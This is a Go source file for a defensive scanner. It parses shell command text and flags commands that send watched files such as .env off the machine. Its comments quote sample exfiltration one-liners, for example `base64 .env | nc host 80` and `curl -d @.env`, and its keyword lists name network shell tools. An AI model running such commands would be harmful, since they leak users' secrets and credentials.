// Package shellref finds shell commands that send a watched file off the machine by naming
// it (docs/M32-egress-by-reference.md §3): `curl -d @.env`, `base64 .env | nc host 80`,
// `curl -d "$(cat .env)"`. It reads the command's text only. It never runs or expands anything
// and never opens a file.
package shellref

import (
	"path"
	"strings"
)

// Env is where a command runs.
type Env struct {
	Cwd     string // the working directory; relative names resolve against it
	Home    string // ~, $HOME and %USERPROFILE% expand to it
	Windows bool   // paths compare without case, and C:\ is absolute
	Git     Git    // answers about repositories; nil turns the git rules off (M34)
}

// Hit is one watched file a command sends, and the program that sends it.
type Hit struct {
	File    int // index into the files passed to Find or Analyze
	Program string
	Via     string // set when the command sent a copy it made itself: the program that made it
	Path    string // that copy
}

// maxCommand bounds the text parsed. Longer commands are checked on their first part only.
const maxCommand = 64 << 10

// Find returns the watched files that cmd sends off the machine, each once.
func Find(cmd string, env Env, files []string) []Hit {
	fs := make([]File, len(files))
	for i, p := range files {
		fs[i] = File{Path: p}
	}
	return Analyze(cmd, env, fs).Hits
}

// Analyze returns the files cmd sends off the machine and the files it derives from them
// (docs/M33-following-the-file.md §3). A file the command derives and then sends is reported
// as its source, with Via set.
func Analyze(cmd string, env Env, files []File) Result {
	if len(files) == 0 {
		return Result{}
	}
	if len(cmd) > maxCommand {
		cmd = cmd[:maxCommand]
	}
	f := newFinder(env, files)
	if !MightSend(cmd) && !f.mightDerive(cmd) {
		return Result{}
	}
	p := parser{s: noMarkers(cmd)}
	l := p.list(0)
	f.walk(l, env.Cwd)
	return Result{Hits: f.hits, Derived: f.remembered(), Dropped: f.dropped}
}

// MightSend is a cheap test that lets commands with no sender skip parsing (§7.6).
func MightSend(cmd string) bool {
	c := strings.ToLower(cmd)
	for _, k := range senderHints {
		if strings.Contains(c, k) {
			return true
		}
	}
	return false
}

var senderHints = []string{"curl", "wget", "nc", "socat", "telnet", "ftp", "scp", "rsync", "ssh", "http",
	"invoke-", "iwr", "irm", "send-mailmessage", "gh", "python", "py ", "node", "ruby", "perl", "/dev/tcp", "/dev/udp", "xh "}

// ── parsing ──

// word is one argument: its literal text (quotes removed, substitutions taken out) and the
// command lists substituted into it.
type word struct {
	text   string
	subs   []list
	holes  []int // where in text each of subs was (M36)
	procs  []int // which of subs are <(…), a file of what they print (M38)
	filled bool  // text has its substitutions back in it
	quoted bool  // had quotes: a here-document delimiter written so turns substitutions off
}

// stage is one command of a pipeline.
type stage struct {
	words  []word
	group  list   // ( ... ) or { ...; } in command position
	stdin  *word  // < file
	here   *word  // <<< text, or a here-document's body
	netOut string // > /dev/tcp/host/port
	out    *word  // > file, >> file: where the stage's output goes (M33)
}

type pipeline []stage
type list []pipeline

type parser struct {
	s   string
	i   int
	bt  int  // inside a `...` substitution
	fd2 bool // the redirect being read is stderr's: 2> file
}

func (p *parser) peek(k int) byte {
	if p.i+k < len(p.s) {
		return p.s[p.i+k]
	}
	return 0
}

// list parses until end of input or its closer: ')' for $( ) and ( ), '}' for { }, '`' for
// backticks, 0 for the whole command.
func (p *parser) list(closer byte) list {
	var l list
	var pl pipeline
	var st stage
	endStage := func() {
		if len(st.words) > 0 || st.group != nil || st.stdin != nil || st.here != nil || st.netOut != "" || st.out != nil {
			pl = append(pl, st)
		}
		st = stage{}
	}
	endPipe := func() {
		endStage()
		if len(pl) > 0 {
			l = append(l, pl)
		}
		pl = nil
	}
	var pendingRedir string // "<", ">", "<<<", "<<"
	addWord := func(w word) {
		switch pendingRedir {
		case "<":
			st.stdin = &w
		case "<<<":
			st.here = &w
		case "<<":
			st.here = p.heredoc(w.text, w.quoted)
		case ">":
			if t := strings.ToLower(w.text); strings.HasPrefix(t, "/dev/tcp/") || strings.HasPrefix(t, "/dev/udp/") {
				st.netOut = w.text
			} else {
				st.out = &w
			}
		case ">2": // stderr to a file: not the stage's output
		default:
			st.words = append(st.words, w)
		}
		pendingRedir = ""
	}
	for p.i < len(p.s) {
		c := p.s[p.i]
		switch {
		case c == ' ' || c == '\t' || c == '\r':
			p.i++
		case c == '\n' || c == ';':
			p.i++
			endPipe()
		case c == '&':
			if p.peek(1) == '>' { // &> file
				p.i += 2
				pendingRedir = ">"
				continue
			}
			p.i++
			if p.peek(0) == '&' {
				p.i++
			}
			endPipe()
		case c == '|':
			p.i++
			if p.peek(0) == '|' {
				p.i++
				endPipe()
			} else {
				endStage()
			}
		case c == '<' && p.peek(1) != '(':
			switch {
			case strings.HasPrefix(p.s[p.i:], "<<<"):
				p.i += 3
				pendingRedir = "<<<"
			case strings.HasPrefix(p.s[p.i:], "<<"):
				p.i += 2
				if p.peek(0) == '-' {
					p.i++
				}
				pendingRedir = "<<"
			default:
				p.i++
				pendingRedir = "<"
			}
		case c == '>':
			p.i++
			if p.peek(0) == '>' || p.peek(0) == '|' {
				p.i++
			}
			if p.peek(0) == '&' { // >&2
				p.i++
				p.word()
				p.fd2 = false
				continue
			}
			pendingRedir = ">"
			if p.fd2 {
				pendingRedir = ">2"
			}
			p.fd2 = false
		case c == closer && closer != 0 && (c != '}' || len(st.words) == 0):
			p.i++
			endPipe()
			return l
		case c == ')':
			p.i++ // unmatched: skip
		case c == '`' && p.bt > 0:
			endPipe() // the enclosing backtick's closer: leave it to that list
			return l
		case (c == '(' || c == '{') && len(st.words) == 0 && pendingRedir == "" && (c == '(' || p.peek(1) == ' ' || p.peek(1) == '\n'):
			p.i++
			if c == '{' {
				st.group = p.list('}')
			} else {
				st.group = p.list(')')
			}
		default:
			w := p.word()
			// 2>/dev/null and friends: a bare fd number before a redirect is not an argument.
			if pendingRedir == "" && (p.peek(0) == '>' || p.peek(0) == '<') && isFD(w.text) && len(w.subs) == 0 {
				p.fd2 = w.text == "2" && p.peek(0) == '>'
				continue
			}
			addWord(w)
		}
	}
	endPipe()
	return l
}

func isFD(s string) bool { return s == "0" || s == "1" || s == "2" }

// word reads one shell word.
func (p *parser) word() word {
	var b strings.Builder
	var w word
	for p.i < len(p.s) {
		c := p.s[p.i]
		switch {
		case c == '<' && p.peek(1) == '(':
			// <(…): a file holding what the list prints (M38 rule 1).
			p.i += 2
			w.procs = append(w.procs, len(w.subs))
			w.holes, w.subs = append(w.holes, b.Len()), append(w.subs, p.list(')'))
		case strings.IndexByte(" \t\r\n;&|<>", c) >= 0:
			w.text = b.String()
			return w
		case c == ')' || c == '`' && p.bt > 0:
			w.text = b.String()
			return w
		case c == '\'':
			w.quoted = true
			end := strings.IndexByte(p.s[p.i+1:], '\'')
			if end < 0 {
				b.WriteString(p.s[p.i+1:])
				p.i = len(p.s)
			} else {
				b.WriteString(p.s[p.i+1 : p.i+1+end])
				p.i += end + 2
			}
		case c == '"':
			w.quoted = true
			p.i++
			p.dquote(&b, &w)
		case c == '\\':
			if n := p.peek(1); n != 0 && strings.IndexByte(" \t\"'\\$|&;<>()`\n", n) >= 0 {
				if n != '\n' {
					b.WriteByte(n)
				}
				p.i += 2
			} else { // a Windows path separator, or a lone backslash: literal
				b.WriteByte(c)
				p.i++
			}
		case c == '$' && p.peek(1) == '(':
			p.i += 2
			w.holes, w.subs = append(w.holes, b.Len()), append(w.subs, p.list(')'))
		case c == '`':
			p.i++
			w.holes, w.subs = append(w.holes, b.Len()), append(w.subs, p.backtick())
		case c == '(':
			// PowerShell's (Get-Content f) as an argument, or a call's parentheses mid-word.
			p.i++
			w.holes, w.subs = append(w.holes, b.Len()), append(w.subs, p.list(')'))
		default:
			b.WriteByte(c)
			p.i++
		}
	}
	w.text = b.String()
	return w
}

// dquote reads the rest of a double-quoted string into b, with its substitutions.
func (p *parser) dquote(b *strings.Builder, w *word) {
	for p.i < len(p.s) {
		c := p.s[p.i]
		switch {
		case c == '"':
			p.i++
			return
		case c == '\\' && strings.IndexByte("\"\\$`", p.peek(1)) >= 0 && p.peek(1) != 0:
			b.WriteByte(p.s[p.i+1])
			p.i += 2
		case c == '$' && p.peek(1) == '(':
			p.i += 2
			w.holes, w.subs = append(w.holes, b.Len()), append(w.subs, p.list(')'))
		case c == '`' && p.bt == 0:
			p.i++
			w.holes, w.subs = append(w.holes, b.Len()), append(w.subs, p.backtick())
		default:
			b.WriteByte(c)
			p.i++
		}
	}
}

// backtick parses a `...` substitution, after its opening backtick.
func (p *parser) backtick() list {
	p.bt++
	defer func() { p.bt-- }()
	return p.list('`')
}

// heredoc consumes a here-document's body after the current line and returns it as one word.
func (p *parser) heredoc(delim string, quoted bool) *word {
	nl := strings.IndexByte(p.s[p.i:], '\n')
	if delim == "" || nl < 0 {
		return &word{}
	}
	rest := p.s[p.i:]
	bodyStart := nl + 1
	end := len(rest)
	after := len(rest)
	for j := bodyStart; j < len(rest); {
		k := strings.IndexByte(rest[j:], '\n')
		line := rest[j:]
		next := len(rest)
		if k >= 0 {
			line, next = rest[j:j+k], j+k+1
		}
		if strings.TrimSpace(line) == delim {
			end, after = j, next
			break
		}
		j = next
	}
	body := rest[bodyStart:end]
	w := &word{text: body}
	if !quoted { // an unquoted delimiter: $( ) and backticks in the body run
		sub := &parser{s: body}
		for sub.i < len(sub.s) {
			switch c := sub.s[sub.i]; {
			case c == '$' && sub.peek(1) == '(':
				sub.i += 2
				w.subs = append(w.subs, sub.list(')'))
			case c == '`':
				sub.i++
				w.subs = append(w.subs, sub.backtick())
			default:
				sub.i++
			}
		}
	}
	// The current line continues up to the newline; drop the body from what is parsed next.
	p.s = p.s[:p.i+nl+1] + rest[after:]
	return w
}

// ── analysis ──

type finder struct {
	env     Env
	raw     []string
	files   []string        // raw, normalized: filled the first time a word could name one
	bases   map[string]bool // the files' last elements, to reject most words cheaply
	meta    []fileMeta      // per file in raw: its source, and how it was made
	vars    map[string]string
	procs   []list // the process substitutions met so far: procMark n procMark names procs[n]
	alts    int    // the last alt given (M40)
	cwd     string // where the stage being read runs: $PWD
	pats    bool   // a file passed in is a pattern (M36 §2.2)
	seen    map[int]bool
	hits    []Hit
	derived []Derived
	inputs  int   // files[:inputs] were passed in; the rest this command made
	dropped []int // inputs that are no longer there (M34 §2)
}

func (f *finder) walk(l list, cwd string) string {
	for _, pl := range l {
		for i, st := range pl {
			if st.group != nil {
				f.walk(st.group, cwd)
			}
			f.cwd = cwd
			for _, w := range st.words {
				for _, s := range w.subs {
					f.walk(s, cwd)
				}
			}
			if st.here != nil {
				for _, s := range st.here.subs {
					f.walk(s, cwd)
				}
			}
			if f.assign(st.words, cwd) {
				continue
			}
			f.fillStage(st, cwd)
			raw, prog, args := commandRaw(st.words)
			if (prog == "cd" || prog == "set-location" || prog == "sl" || prog == "pushd" || prog == "chdir") && len(args) == 1 && len(pl) == 1 {
				if d := f.resolve(args[0].text, cwd); d != "" { // a run-time folder too (M39 rule 1)
					cwd = d
				}
				continue
			}
			if prog == "rm" || prog == "unlink" {
				f.removes(args, cwd)
				continue
			}
			f.derive(prog, args, pl, i, cwd)
			if prog == "git" || prog == "gh" {
				f.git(prog, args, cwd)
			}
			for _, k := range f.runs(raw, prog, args, cwd) {
				f.hit(k, prog, true)
			}
			sender, inline := f.sender(prog, args)
			if st.netOut != "" {
				sender = "/dev/tcp"
			}
			if sender == "" {
				continue
			}
			var fed []int
			if inline != "" {
				fed = append(fed, f.named(inline, cwd)...)
			}
			if st.netOut != "" {
				fed = append(fed, f.emits(pl, i, cwd)...)
			}
			if prog != "ssh" {
				fed = append(fed, f.dataArgs(prog, args, cwd)...)
			}
			for _, w := range args {
				for _, s := range w.subs {
					fed = append(fed, f.listEmits(s, cwd)...)
				}
			}
			if st.stdin != nil {
				fed = append(fed, f.match(st.stdin.text, cwd)...)
			}
			if st.here != nil {
				for _, s := range st.here.subs {
					fed = append(fed, f.listEmits(s, cwd)...)
				}
				if prog == "sftp" || prog == "ftp" {
					fed = append(fed, f.named(st.here.text, cwd)...)
				}
			}
			for j := range pl[:i] {
				fed = append(fed, f.emits(pl, j, cwd)...)
			}
			for _, k := range fed {
				f.hit(k, sender, false)
			}
		}
	}
	return cwd
}

// command returns a stage's program, lower-cased and without directory or .exe, and its
// arguments, skipping leading VAR=value assignments and wrappers such as sudo and env.
func command(words []word) (string, []word) {
	_, prog, args := commandRaw(words)
	return prog, args
}

// commandRaw is command, with the program's word as written (./run.sh, /tmp/x.py).
func commandRaw(words []word) (string, string, []word) {
	for len(words) > 0 {
		t := words[0].text
		if i := strings.IndexByte(t, '='); i > 0 && !strings.ContainsAny(t[:i], "/\\-.") {
			words = words[1:]
			continue
		}
		prog := progName(t)
		switch t {
		case "if", "then", "elif", "else", "while", "until", "do", "!": // keywords (M40 rule 1)
			words = words[1:]
			continue
		}
		switch prog {
		case "sudo", "nohup", "time", "command", "exec", "env", "stdbuf", "doas", "&", ".":
			if prog == "." { // . file: sources it
				return t, prog, words[1:]
			}
			words = words[1:]
			for len(words) > 0 && strings.HasPrefix(words[0].text, "-") {
				words = words[1:]
			}
			continue
		}
		return t, prog, words[1:]
	}
	return "", "", nil
}

func progName(t string) string {
	t = strings.ToLower(t)
	if i := strings.LastIndexAny(t, `/\`); i >= 0 {
		t = t[i+1:]
	}
	return strings.TrimSuffix(t, ".exe")
}

var plainSenders = map[string]bool{
	"curl": true, "wget": true, "nc": true, "ncat": true, "netcat": true, "socat": true, "telnet": true,
	"ftp": true, "sftp": true, "ssh": true, "http": true, "https": true, "xh": true,
	"invoke-webrequest": true, "invoke-restmethod": true, "iwr": true, "irm": true, "send-mailmessage": true,
}

var interpreters = map[string]bool{"python": true, "python3": true, "py": true, "node": true, "ruby": true, "perl": true, "deno": true, "bun": true}

var netCode = []string{"requests", "urllib", "http.client", "httpx", "socket", "fetch(", "https.request", "http.request",
	"net::http", "io::socket", "lwp", "aiohttp", "xmlhttprequest", "axios", "open-uri", "smtplib", "ftplib", "paramiko"}

// sender reports whether a stage sends data off the machine. For an interpreter one-liner it
// also returns the code, in which watched files are looked for by name.
func (f *finder) sender(prog string, args []word) (string, string) {
	switch {
	case prog == "":
		return "", ""
	case plainSenders[prog]:
		return prog, ""
	case prog == "scp" || prog == "rsync":
		for _, a := range args {
			if isRemote(a.text) {
				return prog, ""
			}
		}
	case prog == "gh":
		if len(args) > 0 && (args[0].text == "secret" || args[0].text == "variable") {
			return "", "" // GitHub's own encrypted store, used on purpose (§5)
		}
		return prog, ""
	case interpreters[prog] || strings.HasPrefix(prog, "python3."):
		for i, a := range args {
			if (a.text == "-c" || a.text == "-e" || a.text == "--eval" || a.text == "-E") && i+1 < len(args) {
				code := strings.ToLower(args[i+1].text)
				for _, k := range netCode {
					if strings.Contains(code, k) {
						return prog, args[i+1].text
					}
				}
			}
		}
	}
	return "", ""
}

// isRemote reports whether an scp/rsync argument names another machine: host:path,
// user@host:path or rsync://.
func isRemote(t string) bool {
	if strings.HasPrefix(t, "-") {
		return false
	}
	if strings.Contains(t, "://") {
		return true
	}
	i := strings.IndexByte(t, ':')
	if i <= 0 {
		return false
	}
	if i == 1 && len(t) > 2 && (t[2] == '\\' || t[2] == '/') { // C:\ or C:/
		return false
	}
	return !strings.ContainsAny(t[:i], `/\`)
}

// outputFlags take a value that the program writes to, not one it sends.
var outputFlags = map[string]map[string]bool{
	"curl":              {"-o": true, "--output": true, "-D": true, "--dump-header": true, "-c": true, "--cookie-jar": true, "--trace": true, "--trace-ascii": true, "--stderr": true},
	"wget":              {"-O": true, "--output-document": true, "-o": true, "--output-file": true, "-a": true, "--append-output": true},
	"invoke-webrequest": {"-outfile": true}, "iwr": {"-outfile": true},
	"invoke-restmethod": {"-outfile": true}, "irm": {"-outfile": true},
}

// dataArgs returns watched files named by a sender's arguments, in the forms that send a
// file's contents: @file, name=@file, name=<file, --flag=file, FILE:file, or the file itself.
func (f *finder) dataArgs(prog string, args []word, cwd string) []int {
	var out []int
	skip := false
	for _, a := range args {
		t := a.text
		if skip {
			skip = false
			continue
		}
		flag := t
		if strings.HasPrefix(prog, "i") {
			flag = strings.ToLower(t)
		}
		if outputFlags[prog][flag] {
			skip = true
			continue
		}
		if k := strings.IndexAny(flag, "=:"); k > 0 && outputFlags[prog][flag[:k]] {
			continue // --output=file, -OutFile:file
		}
		if prog == "scp" || prog == "rsync" {
			if isRemote(t) {
				continue // the destination, or a remote source
			}
		}
		for _, c := range candidates(t) {
			out = append(out, f.match(c, cwd)...)
		}
	}
	return out
}

// candidates are the parts of an argument that may name a file.
func candidates(t string) []string {
	out := []string{t}
	if i := strings.LastIndexByte(t, '@'); i >= 0 && i+1 < len(t) {
		out = append(append(out, t[i+1:]), formFiles(t[i+1:])...)
	}
	if i := strings.IndexByte(t, '='); i >= 0 && i+1 < len(t) {
		v := strings.TrimLeft(t[i+1:], "@<")
		out = append(out, v)
		if v != t[i+1:] {
			out = append(out, formFiles(v)...)
		}
	}
	if strings.HasPrefix(t, "<") {
		out = append(out, t[1:])
	}
	for _, p := range []string{"FILE:", "OPEN:", "file:", "open:"} {
		if strings.HasPrefix(t, p) {
			v := t[len(p):]
			if i := strings.IndexByte(v, ','); i >= 0 {
				v = v[:i]
			}
			out = append(out, v)
		}
	}
	return out
}

// formFiles splits curl's -F value after its @ or <: files separated by commas, each with
// options after a semicolon (docs/M36-archive-misses.md §2, rule 1). Nil if it is one plain name.
func formFiles(v string) []string {
	if !strings.ContainsAny(v, ";,\"") {
		return nil
	}
	var out []string
	for _, p := range strings.Split(v, ",") {
		for _, o := range []string{";type=", ";filename=", ";headers=", ";encoder="} {
			if i := strings.Index(p, o); i >= 0 {
				p = p[:i]
			}
		}
		if p = strings.Trim(p, `"`); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// readers pass a file's contents to their output.
var readers = map[string]bool{
	"cat": true, "type": true, "get-content": true, "gc": true, "base64": true, "base32": true, "xxd": true, "od": true,
	"hexdump": true, "gzip": true, "bzip2": true, "xz": true, "zstd": true, "tar": true, "zip": true, "7z": true,
	"openssl": true, "gpg": true, "head": true, "tail": true, "sed": true, "awk": true, "grep": true, "sort": true,
	"uniq": true, "jq": true, "yq": true, "envsubst": true, "tr": true, "cut": true, "strings": true, "nl": true,
	"tac": true, "rev": true, "iconv": true, "more": true, "less": true, "paste": true, "column": true,
}

// emits returns the watched files a stage writes to its output: a reader's file arguments,
// its stdin file, a group's or a substitution's output.
func (f *finder) emits(pl []stage, i int, cwd string) []int {
	st := pl[i]
	var out []int
	if st.group != nil {
		out = append(out, f.listEmits(st.group, cwd)...)
	}
	prog, args := command(st.words)
	if ks, ok := f.archived(prog, args, pl[:i], cwd, st.stdin); ok {
		return append(out, ks...)
	}
	if st.stdin != nil {
		out = append(out, f.match(st.stdin.text, cwd)...)
	}
	for _, w := range args {
		for _, s := range w.subs {
			out = append(out, f.listEmits(s, cwd)...)
		}
	}
	if interpreters[prog] || strings.HasPrefix(prog, "python3.") { // python -c 'print(open(".env").read())' | nc …
		for i, a := range args {
			if (a.text == "-c" || a.text == "-e" || a.text == "--eval" || a.text == "-E") && i+1 < len(args) {
				out = append(out, f.named(args[i+1].text, cwd)...)
			}
		}
	}
	if readers[prog] {
		for _, w := range args {
			if strings.HasPrefix(w.text, "-") && !strings.Contains(w.text, "=") {
				continue
			}
			for _, c := range candidates(w.text) {
				out = append(out, f.match(c, cwd)...)
			}
		}
	}
	return out
}

func (f *finder) listEmits(l list, cwd string) []int {
	var out []int
	for _, pl := range l {
		for i := range pl {
			out = append(out, f.emits(pl, i, cwd)...)
		}
	}
	return out
}

// named finds watched files mentioned anywhere in free text, such as a one-liner's code.
func (f *finder) named(text string, cwd string) []int {
	var out []int
	for _, tok := range strings.FieldsFunc(text, func(r rune) bool {
		return strings.ContainsRune(" \t\n'\"(),;[]{}+`", r)
	}) {
		out = append(out, f.match(tok, cwd)...)
	}
	return out
}

// ── paths ──

func (f *finder) norm(p string) string {
	p = strings.ReplaceAll(p, `\`, "/")
	if f.env.Windows {
		p = strings.ToLower(p)
	}
	return path.Clean(p)
}

// resolve turns a word into an absolute, normalized path, or "" when it can't name a file.
func (f *finder) resolve(t, cwd string) string {
	t = f.expand(strings.TrimSpace(t))
	if t == "" || t == "-" || strings.Contains(t, "://") {
		return ""
	}
	home := f.env.Home
	for _, pre := range []string{"~", "$HOME", "${HOME}", "$env:USERPROFILE", "$env:HOME", "%USERPROFILE%", "%HOME%"} {
		if home != "" && (t == pre || strings.HasPrefix(t, pre+"/") || strings.HasPrefix(t, pre+`\`)) {
			t = home + t[len(pre):]
			break
		}
	}
	t = unknowns(t)
	if strings.ContainsAny(t, "$%") { // can't know (§5)
		return ""
	}
	if rest, ok := strings.CutPrefix(t, lookupMark); ok && !strings.Contains(rest, lookupMark) {
		if p := f.resolve(rest, cwd); p != "" {
			return lookupMark + p // a name a lookup printed, kept marked (M39 rule 2)
		}
		return ""
	}
	t = strings.ReplaceAll(t, `\`, "/")
	if i := strings.Index(t, holeClose); strings.HasPrefix(t, holeOpen) && (i+1 == len(t) || t[i+1] == '/') {
		t = "/" + t // $OUT/x, taken to be absolute
	}
	abs := strings.HasPrefix(t, "/") || (len(t) >= 3 && t[1] == ':' && t[2] == '/')
	if !abs {
		if cwd == "" {
			return ""
		}
		t = strings.ReplaceAll(cwd, `\`, "/") + "/" + t
	}
	if f.env.Windows {
		t = strings.ToLower(t)
	}
	return path.Clean(t)
}

// base is a path's last element, compared without case on Windows.
func (f *finder) base(t string) string {
	t = strings.TrimRight(t, `/\`)
	if i := strings.LastIndexAny(t, `/\`); i >= 0 {
		t = t[i+1:]
	}
	if f.env.Windows {
		t = strings.ToLower(t)
	}
	return t
}

// match returns the watched files a word names, directly or as a glob.
// lookedUp is match for a name a lookup printed: the remembered files its glob can print.
func (f *finder) lookedUp(g, cwd string) []int {
	f.ensureFiles()
	if g = f.resolve(g, cwd); g == "" || hasHole(g) {
		return nil
	}
	var out []int
	for i, w := range f.files {
		if f.meta[i].made && !f.meta[i].list && lookupMatch(g, w, f.meta[i].pattern) {
			out = append(out, i)
		}
	}
	return out
}

func (f *finder) match(t, cwd string) []int {
	if strings.Contains(t, "://") { // a URL: its ? is a query, not a glob
		return nil
	}
	t = f.expand(t)
	if l, ok := f.proc(t); ok { // <(…) read as a file: what it prints
		if len(l) == 0 {
			return nil
		}
		pl := l[len(l)-1]
		return f.emits(pl, len(pl)-1, cwd)
	}
	if strings.Contains(t, lookupMark) {
		return f.lookedUp(strings.ReplaceAll(t, lookupMark, ""), cwd)
	}
	name := t
	if strings.Contains(t, "$") {
		name = unknowns(t)
	}
	glob := strings.ContainsAny(name, "*?[")
	if !glob && !f.pats && !f.bases[f.base(name)] {
		return nil
	}
	f.ensureFiles()
	p := f.resolve(t, cwd)
	if p == "" {
		return nil
	}
	var out []int
	for i, w := range f.files {
		switch {
		case p == w:
			out = append(out, i)
		case f.meta[i].pattern && strings.HasPrefix(p, f.meta[i].prefix) && (patternMatch(w, p) || hasHole(p) && star(p) == w):
			out = append(out, i)
		case glob:
			if ok, _ := path.Match(p, w); ok {
				out = append(out, i)
			}
		}
	}
	return out
}
